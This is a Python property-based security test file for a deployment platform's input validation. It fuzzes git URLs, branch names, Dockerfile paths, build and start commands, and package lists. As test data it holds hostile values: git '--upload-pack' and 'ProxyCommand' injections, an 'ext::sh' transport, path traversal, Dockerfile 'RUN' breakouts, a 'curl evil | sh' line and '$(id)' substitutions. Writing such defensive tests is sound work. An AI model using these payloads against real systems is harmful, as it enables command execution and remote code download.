"""Property-based tests for the user values that reach git, the generated
Dockerfile and the build scripts (issue #306).

repo_url and branch reach `git` on the control plane (gitutil.py) and in
build pods (fetch.sh). main_file and output_dir are spliced into
Dockerfile.orbital lines. build_command runs in the build. The names in a
repository's packages.txt, and the admin's allowlist and apt URLs, are
spliced into the system-packages stage (issue #362). A python app's
start_command becomes the image's CMD (issue #361). Example-based
tests (test_detect.py) only cover the cases someone thought of; these
generate hostile values (newlines, quotes, backslashes, `..`, absolute
paths, unicode, shell metacharacters, option-like and very long strings)
and check that each one is either rejected by the API schema or used
exactly as intended.
"""

from __future__ import annotations

import json
import os
import re
import shlex
import subprocess
from pathlib import Path, PurePosixPath

import pytest
from hypothesis import HealthCheck, assume, example, given, settings
from hypothesis import strategies as st
from pydantic import ValidationError

from orbital import gitutil
from orbital.config import DEBIAN_PACKAGE_RE, Settings
from orbital.k8s.scripts import DETECT_SH, FETCH_SH
from orbital.schemas import AppCreate, AppUpdate, start_command_argv, start_command_cmd

EXAMPLES = int(os.environ.get("ORBITAL_PROPERTY_EXAMPLES", "150"))
SLOW = settings(
    max_examples=EXAMPLES,
    deadline=None,
    suppress_health_check=[HealthCheck.function_scoped_fixture, HealthCheck.too_slow],
)

# characters that matter to a shell, a Dockerfile, git or a path
HOSTILE = list("\n\r\t \"'`\\$;&|<>(){}[]*?!#~^:@=%,./-+") + ["\x00", "\x7f", "é", "ü", "‮"]
hostile_text = st.text(
    alphabet=st.one_of(st.sampled_from(HOSTILE), st.characters(codec="utf-8")), max_size=60
)
option_like = st.builds(lambda name, val: f"--{name}={val}", st.sampled_from(
    ["upload-pack", "config", "template", "exec", "receive-pack"]), hostile_text)  # fmt: skip
long_text = st.text(alphabet="ab/.-", min_size=200, max_size=3000)
any_value = st.one_of(hostile_text, option_like, long_text)


def _accepted(build) -> object | None:
    try:
        return build()
    except ValidationError:
        return None


# -- repo_url and branch: what reaches git ----------------------------------------


def _git(*args: str, cwd: Path | None = None) -> subprocess.CompletedProcess:
    return subprocess.run(["git", *args], capture_output=True, text=True, cwd=cwd)


@SLOW
@given(url=st.one_of(any_value, st.builds(
    lambda scheme, rest: scheme + rest,
    st.sampled_from(["https://", "http://", "ssh://", "file://", "ext::", "git@", "/", "-", ""]),
    hostile_text,
)))  # fmt: skip
@example(url="--upload-pack=touch /tmp/pwned")
@example(url="/etc")
@example(url="file:///etc")
@example(url="ext::sh -c id")
@example(url="ssh://-oProxyCommand=id/x")
@example(url="git@-oProxyCommand=id:x")
@example(url="https://github.com/a/b\n--upload-pack=x")
@example(url="https://github.com/a/b\n")
@example(url="git@github.com:a/b\n")
def test_an_accepted_repo_url_is_a_remote_url_git_cannot_read_as_an_option(url):
    app = _accepted(lambda: AppCreate(slug="a", repo_url=url))
    if app is None:
        return
    assert not url.startswith("-")
    assert not any(c.isspace() or ord(c) < 32 or c == "\x7f" for c in url)
    if "://" in url:
        scheme, _, rest = url.partition("://")
        assert scheme in ("https", "http", "ssh")
        host = rest.split("/", 1)[0].rpartition("@")[2]
        assert host and not host.startswith("-")
    else:  # scp-like user@host:path
        user, _, rest = url.partition("@")
        host, _, path = rest.partition(":")
        assert user and host and path
        assert not host.startswith("-") and not path.startswith("-")


@SLOW
@given(branch=any_value)
@example(branch="../../../../tmp")
@example(branch="-x")
@example(branch="--upload-pack=id")
@example(branch="main\nx")
@example(branch="a..b")
@example(branch="x.lock")
def test_an_accepted_branch_is_one_git_accepts_and_stays_under_refs_heads(branch):
    app = _accepted(lambda: AppCreate(slug="a", repo_url="https://h/a", branch=branch))
    update = _accepted(lambda: AppUpdate(branch=branch))
    assert (app is None) == (update is None), "create and update agree"
    if app is None:
        return
    # git is the oracle: it must accept the name as a branch
    assert _git("check-ref-format", "--branch", branch).returncode == 0, branch
    assert not branch.startswith("-")
    ref = PurePosixPath("refs/heads") / branch
    assert ".." not in ref.parts and ref.parts[:2] == ("refs", "heads")


@pytest.fixture
def canary(tmp_path) -> Path:
    return tmp_path / "pwned"


@SLOW
@given(
    url=st.one_of(option_like, st.sampled_from(["/", "/tmp", ".", "file:///", "ext::sh -c id"])),
    branch=st.one_of(st.just("main"), st.just("../../../../../../tmp"), hostile_text),
)
def test_git_never_runs_a_command_or_reads_a_local_path_whatever_is_stored(url, branch, canary):
    """Defence in depth, for rows stored before the schema validated these
    fields: gitutil passes `--` and only allows remote transports."""
    assume("\x00" not in url + branch)
    hostile = f"--upload-pack=touch {canary};false" if url.startswith("--") else url
    with pytest.raises(gitutil.GitError):
        gitutil.resolve_branch_head(hostile, branch, timeout=10)
    assert not canary.exists()


def test_the_fetch_script_never_runs_a_command_from_the_repo_url(tmp_path, canary):
    script = tmp_path / "fetch.sh"
    script.write_text(FETCH_SH)
    for url in (f"--upload-pack=touch {canary};false", "/tmp", "file:///tmp"):
        result = subprocess.run(
            ["sh", str(script)],
            env={
                "PATH": "/usr/bin:/bin",
                "SRC_DIR": str(tmp_path / "src"),
                "REPO_URL": url,
                "BRANCH": "main",
                "HOME": str(tmp_path),
            },  # fmt: skip
            capture_output=True,
            text=True,
        )
        assert result.returncode != 0, result.stdout
        assert not canary.exists()


# -- main_file and output_dir: spliced into the Dockerfile ------------------------

path_like = st.lists(
    st.one_of(hostile_text, st.sampled_from(["..", ".", "", "src", "app.py", "a b"])),
    min_size=1,
    max_size=5,
).map("/".join)


def _detect(src: Path, **env: str) -> subprocess.CompletedProcess:
    script = src.parent / "detect.sh"
    script.write_text(DETECT_SH)
    return subprocess.run(
        ["sh", str(script)],
        env={"PATH": "/usr/bin:/bin", "SRC_DIR": str(src), "BASE_IMAGE": "base:1", **env},
        capture_output=True,
        text=True,
    )


def _instructions(dockerfile: str) -> list[list[str]]:
    """Each line as words: a value that broke out of its instruction shows up
    as an extra line or extra words."""
    return [line.split(" ") for line in dockerfile.splitlines()]


def _fresh(tmp_path_factory) -> Path:
    src = tmp_path_factory.mktemp("repo") / "src"
    src.mkdir()
    return src


@SLOW
@given(main_file=path_like)
@example(main_file="../../etc/passwd")
@example(main_file='app.py", "--server.port=1')
@example(main_file="app.py\nRUN id")
@example(main_file="/abs/app.py")
@example(main_file="-/0")
@example(main_file="app.py\n")
def test_an_accepted_main_file_is_the_streamlit_entrypoint_and_nothing_more(
    main_file, tmp_path_factory
):
    app = _accepted(lambda: AppCreate(slug="a", repo_url="https://h/a", main_file=main_file))
    assert (app is None) == (_accepted(lambda: AppUpdate(main_file=main_file)) is None)
    if app is None:
        return
    assert not main_file.startswith(("/", "-")) and ".." not in main_file.split("/")
    src = _fresh(tmp_path_factory)
    entry = src / main_file
    entry.parent.mkdir(parents=True, exist_ok=True)
    entry.write_text("import streamlit\n")
    assert entry.resolve().is_relative_to(src.resolve())
    result = _detect(src, MAIN_FILE=main_file)
    assert result.returncode == 0, result.stdout + result.stderr
    lines = _instructions((src / "Dockerfile.orbital").read_text())
    assert [w[0] for w in lines] == ["FROM", "WORKDIR", "COPY", "USER", "ENV", "EXPOSE", "CMD"]
    cmd = json.loads(" ".join(lines[-1][1:]))
    assert cmd[:3] == ["streamlit", "run", main_file]
    assert all(arg.startswith("--") for arg in cmd[3:])


@SLOW
@given(output_dir=path_like)
@example(output_dir="../..")
@example(output_dir="dist /etc")
@example(output_dir="dist\nRUN id")
@example(output_dir="dist\n")
def test_an_accepted_output_dir_is_copied_and_nothing_more(output_dir, tmp_path_factory):
    app = _accepted(
        lambda: AppCreate(
            slug="a", repo_url="https://h/a", app_type="static", output_dir=output_dir
        )  # fmt: skip
    )
    assert (app is None) == (_accepted(lambda: AppUpdate(output_dir=output_dir)) is None)
    if app is None:
        return
    src = _fresh(tmp_path_factory)
    target = src / output_dir
    assert target.resolve().is_relative_to(src.resolve())
    target.mkdir(parents=True, exist_ok=True)
    result = _detect(src, APP_TYPE="static", OUTPUT_DIR=output_dir)
    assert result.returncode == 0, result.stdout + result.stderr
    lines = _instructions((src / "Dockerfile.orbital").read_text())
    assert lines == [
        ["FROM", "base:1"],
        ["COPY", "--chown=1000:1000", output_dir, "/usr/share/nginx/html"],
    ]


# -- build_command: runs in the build, never spliced into the Dockerfile ----------


@SLOW
@given(build_command=st.one_of(hostile_text, option_like, long_text).filter(
    lambda c: "\x00" not in c and c.strip() != ""))  # fmt: skip
@example(build_command='npm run build"\nRUN curl evil | sh\n#')
@example(build_command="npm run build\\\nUSER root")
@example(build_command="$(id) `id` ; id && id || id")
def test_build_command_reaches_the_build_only_through_its_script_file(
    build_command, tmp_path_factory
):
    """Any build_command is accepted (it is the app's own build step), so the
    property is about where it goes: verbatim into the script file, and the
    Dockerfile is the same fixed list of instructions whatever it is."""
    app = AppCreate(slug="a", repo_url="https://h/a", app_type="static",
                    build_command=build_command)  # fmt: skip
    assert app.build_command == build_command
    src = _fresh(tmp_path_factory)
    (src / "package.json").write_text("{}")
    result = _detect(src, APP_TYPE="static", BUILD_COMMAND=build_command, OUTPUT_DIR="dist")
    assert result.returncode == 0, result.stdout + result.stderr
    script = (src / ".orbital-build-command.sh").read_bytes()
    assert script == (build_command + "\n").encode()
    assert (src / "Dockerfile.orbital").read_text().splitlines() == [
        "FROM node:20-alpine AS build",
        "WORKDIR /src",
        "COPY . .",
        "RUN npm ci || npm install",
        f"RUN sh {shlex.quote('.orbital-build-command.sh')}",
        "FROM base:1",
        "COPY --from=build --chown=1000:1000 /src/dist /usr/share/nginx/html",
        "COPY --from=build /src/package.json /opt/app-manifest/package.json",
    ]


# -- start_command: the image's CMD, as a JSON array (issue #361) -----------------

command_word = st.one_of(
    hostile_text,
    st.sampled_from(["uvicorn", "main:app", "--port", "$PORT", "${PORT}", "$PORTS", "0.0.0.0:$PORT",
                     "-c", "RUN", "CMD", "\\", '"', "'", "]", "[", "#"]),  # fmt: skip
)
start_commands = st.one_of(
    hostile_text,
    option_like,
    long_text,
    # well-formed commands of hostile words, as a user would quote them
    st.lists(command_word, min_size=1, max_size=8).map(shlex.join),
)


@SLOW
@given(command=start_commands)
@example(command='uvicorn main:app"]\nRUN id\nCMD ["x')
@example(command="gunicorn app:server \\\nUSER root")
@example(command="python app.py \\")
@example(command="sh -c 'id; $(id) `id`'")
@example(command="env PORT=$PORT python app.py # comment")
@example(command="'python app.py\nRUN id'")
@example(command="python -c 'print(1)' ]")
def test_an_accepted_start_command_is_exactly_the_images_cmd(command, tmp_path_factory):
    """Whatever the command, the Dockerfile is the same fixed list of
    instructions and its CMD, parsed back as BuildKit does (JSON), is the
    command's words - $PORT replaced, nothing run by a shell."""
    app = _accepted(lambda: AppCreate(slug="a", repo_url="https://h/a", app_type="python",
                                      start_command=command))  # fmt: skip
    assert (app is None) == (_accepted(lambda: AppUpdate(start_command=command)) is None)
    if app is None:
        return
    assert app.start_command == command.strip()
    assert not any(ord(c) < 32 or c == "\x7f" for c in command.strip())
    argv = start_command_argv(command, 8501)
    assert argv and argv[0] and not argv[0].startswith("-")
    assert argv == [w.replace("${PORT}", "8501") for w in argv]  # (none left)
    src = _fresh(tmp_path_factory)
    result = _detect(src, APP_TYPE="python", START_COMMAND_JSON=start_command_cmd(command, 8501))
    assert result.returncode == 0, result.stdout + result.stderr
    lines = (src / "Dockerfile.orbital").read_text().split("\n")
    assert lines[-1] == ""
    assert [line.split(" ")[0] for line in lines[:-1]] == [
        "FROM", "WORKDIR", "COPY", "USER", "ENV", "EXPOSE", "CMD",
    ]  # fmt: skip
    cmd = lines[-2].removeprefix("CMD ")
    assert not cmd.endswith("\\")  # no line continuation into a next instruction
    assert json.loads(cmd) == argv


# -- packages.txt: only allowed Debian names reach the Dockerfile (issue #362) -----

ALLOWLIST = ["graphviz", "poppler-utils", "g++", "libc6.1", "tesseract-ocr"]
package_word = st.one_of(
    st.sampled_from(ALLOWLIST),
    st.sampled_from(["ffmpeg", "Graphviz", "a", "-y", "graph*", "*", "$(id)", "g+", "lib\\n"]),
    hostile_text,
)
packages_line = st.builds(
    lambda words, comment, eol: " ".join(words) + comment + eol,
    st.lists(package_word, max_size=3),
    st.sampled_from(["", " # a comment", "#", "\t"]),
    st.sampled_from(["\n", "\r\n", ""]),
)


def _package_words(content: str) -> list[str]:
    """What detect.sh reads from packages.txt, modelled: per line, '#' starts
    a comment; CR is a space; words are separated by spaces and tabs."""
    words = []
    for line in content.split("\n"):
        line = line.split("#", 1)[0].replace("\r", " ")
        words += [w for w in re.split("[ \t]+", line) if w]
    return words


@SLOW
@given(lines=st.lists(packages_line, max_size=6))
@example(lines=["graphviz\n", "$(touch pwned)\n"])
@example(lines=["g++ libc6.1\r\n", "graphviz # dot\n", "graphviz"])
@example(lines=["graphviz\nRUN id\n"])
@example(lines=["* graphv?z\n"])
def test_packages_txt_installs_exactly_its_allowed_packages_or_fails(lines, tmp_path_factory):
    """Either every word of packages.txt is an allowed Debian package name and
    the stage installs exactly that set (sorted, once each), or the build
    fails naming each word that isn't, without writing a Dockerfile."""
    content = "".join(lines)
    assume("\x00" not in content)
    src = _fresh(tmp_path_factory)
    (src / "app.py").write_text("import streamlit\n")
    (src / "packages.txt").write_bytes(content.encode())
    result = subprocess.run(
        ["sh", str(_script(src))],
        env={"PATH": "/usr/bin:/bin", "SRC_DIR": str(src), "BASE_IMAGE": "base:1",
             "MAIN_FILE": "app.py", "SYSTEM_PACKAGES_ALLOWED": " ".join(ALLOWLIST)},
        capture_output=True,
    )  # fmt: skip
    # split("\n"): splitlines() also splits on characters such as \x1e
    out = result.stdout.decode(errors="surrogateescape").split("\n")
    words = _package_words(content)
    invalid = [w for w in words if not DEBIAN_PACKAGE_RE.fullmatch(w)]
    denied = [w for w in words if DEBIAN_PACKAGE_RE.fullmatch(w) and w not in ALLOWLIST]
    if invalid or denied:
        assert result.returncode == 1, out
        assert not (src / "Dockerfile.orbital").exists()
        prefix = "[detect] ERROR: ./packages.txt: "
        assert (prefix + "not Debian package names: " + " ".join(invalid) in out) == bool(invalid)
        assert (prefix + "not allowed on this platform: " + " ".join(denied) in out) == bool(
            denied
        )
        return
    assert result.returncode == 0, out
    dockerfile = (src / "Dockerfile.orbital").read_text().splitlines()
    if not words:
        assert dockerfile[0] == "FROM base:1"
        return
    assert dockerfile[:6] == [
        "FROM base:1 AS system-packages",
        "RUN --mount=type=cache,target=/var/cache/apt,sharing=locked \\",
        "    --mount=type=cache,target=/var/lib/apt/lists,sharing=locked \\",
        "    apt-get update && \\",
        "    DEBIAN_FRONTEND=noninteractive apt-get install -y --no-install-recommends "
        + " ".join(sorted(set(words))),
        "FROM system-packages",
    ]
    assert [w.split(" ")[0] for w in dockerfile[6:]] == [
        "WORKDIR", "COPY", "USER", "ENV", "EXPOSE", "CMD"
    ]  # fmt: skip


def _script(src: Path) -> Path:
    script = src.parent / "detect.sh"
    script.write_text(DETECT_SH)
    return script


LOWER_DIGITS = "abcdefghijklmnopqrstuvwxyz0123456789"


@SLOW
@given(name=st.one_of(hostile_text, st.text(alphabet="abz09+-._A", max_size=6)))
@example(name="g++")
@example(name="7z")
@example(name="a")
@example(name="-y")
@example(name="graphviz\n")
def test_an_allowlist_entry_is_accepted_exactly_when_it_is_a_debian_package_name(name):
    """The oracle is Debian Policy §5.6.1, written out: lower-case letters,
    digits, '+', '-' and '.', at least two characters, starting with a letter
    or a digit."""
    accepted = _accepted(lambda: Settings(system_packages_allowed=[name])) is not None
    policy = (
        len(name) >= 2 and name[0] in LOWER_DIGITS and all(c in LOWER_DIGITS + "+-." for c in name)
    )
    assert accepted == policy, name


@SLOW
@given(url=st.builds(
    lambda scheme, rest: scheme + rest,
    st.sampled_from(["http://", "https://", "ftp://", "", "http://user:pw@"]),
    hostile_text,
))  # fmt: skip
@example(url="http://proxy:3128/$(id)")
@example(url="http://proxy:3128\nRUN id")
@example(url="https://mirror/#g; id; #")
def test_an_accepted_apt_url_is_a_plain_url_safe_in_a_dockerfile_and_a_shell(url):
    """apt_proxy and apt_mirror are written into the generated Dockerfile
    (and a sed expression delimited by '#'), and show in build logs."""
    for field in ("apt_proxy", "apt_mirror"):
        settings = _accepted(lambda: Settings(**{field: url}))  # noqa: B023
        if settings is None or not url:
            continue
        assert url.startswith(("http://", "https://"))
        rest = url.split("://", 1)[1]
        assert rest and not rest.startswith(("/", ":"))
        assert url.isascii() and url.isprintable()
        assert not set(url) & set(" \"'`\\$;&|<>(){}[]*?!#@=,^")  # no credentials either
        assert getattr(settings, field) == url.rstrip("/")


# -- fixed examples, found by mutation testing: random inputs rarely hit them ------


def _error(build) -> str:
    try:
        build()
    except ValidationError as e:
        return e.errors()[0]["msg"]
    raise AssertionError("accepted")


@pytest.mark.parametrize(
    "branch",
    ["a/", "release.", "topic.lock", "@", ".hidden", "feat/.x", "/main", "-x", "a" * 256],
)
def test_branches_git_refuses_are_refused(branch):
    message = _error(lambda: AppCreate(slug="a", repo_url="https://h/a", branch=branch))
    assert message == "Value error, branch is not a valid git branch name"


def test_the_longest_branch_and_url_are_accepted():
    from orbital.schemas import MAX_BRANCH_LENGTH, MAX_REPO_URL_LENGTH

    longest_url = "https://h/" + "a" * (MAX_REPO_URL_LENGTH - len("https://h/"))
    app = AppCreate(slug="a", repo_url=longest_url, branch="b" * MAX_BRANCH_LENGTH)
    assert len(app.repo_url) == MAX_REPO_URL_LENGTH and len(app.branch) == MAX_BRANCH_LENGTH
    assert "remote git URL" in _error(lambda: AppCreate(slug="a", repo_url=longest_url + "a"))


@pytest.mark.parametrize(
    ("main_file", "message"),
    [
        ("/app.py", "main_file must be a relative path (no leading '/')"),
        ("-app.py", "main_file must not start with '-'"),
        ("src//app.py", "main_file must not contain empty path segments"),
        ("../app.py", "main_file must not contain '..' segments"),
        ("app$.py", "main_file may only contain letters, digits, '.', '_', '-' and '/'"),
        ("src/./app.py", "main_file must name a file (no '.' path segments)"),
    ],
)
def test_each_bad_path_says_what_is_wrong(main_file, message):
    assert _error(lambda: AppCreate(slug="a", repo_url="https://h/a", main_file=main_file)) == (
        f"Value error, {message}"
    )


def test_a_bad_repo_url_says_what_is_expected():
    assert _error(lambda: AppCreate(slug="a", repo_url="ftp://h/a")) == (
        "Value error, repo_url must be a remote git URL: https://host/path, ssh://host/path "
        "or user@host:path"
    )
